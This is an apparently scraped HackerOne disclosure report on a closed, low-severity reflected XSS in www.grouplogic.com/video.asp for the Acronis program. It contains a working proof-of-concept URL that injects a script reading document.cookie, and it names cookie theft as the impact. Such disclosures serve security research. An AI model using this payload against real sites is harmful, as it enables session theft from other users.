---
title: "Reflected XSS on www.grouplogic.com/video.asp"
type: raw-vuln-report
source: hackerone
program: acronis
platform_id: "859802"
url: https://hackerone.com/reports/859802
severity: low
state: closed
published: 2021-04-13
submitted: 2020-04-26
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS on www.grouplogic.com/video.asp

## Report Details
- **Report ID**: 859802
- **URL**: https://hackerone.com/reports/859802
- **State**: Closed
- **Severity**: low
- **Submitted**: 2020-04-26T17:29:49.056Z
- **Disclosed**: 2021-04-13T13:23:49.531Z

## Reporter
- **Username**: ali
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: acronis

## Vulnerability Information
Hello there,
I hope you are well!

PoC:
http://www.grouplogic.com/video.asp?v=Acroxx1%22%3C/script%3E%3Cscript%3Ealert(document.cookie)%3C/script%3Es_aE&e=mp4&width=560&height=315

## Impact

Stealing cookies

Best Regards,
@mygf

## Attachments
No attachments
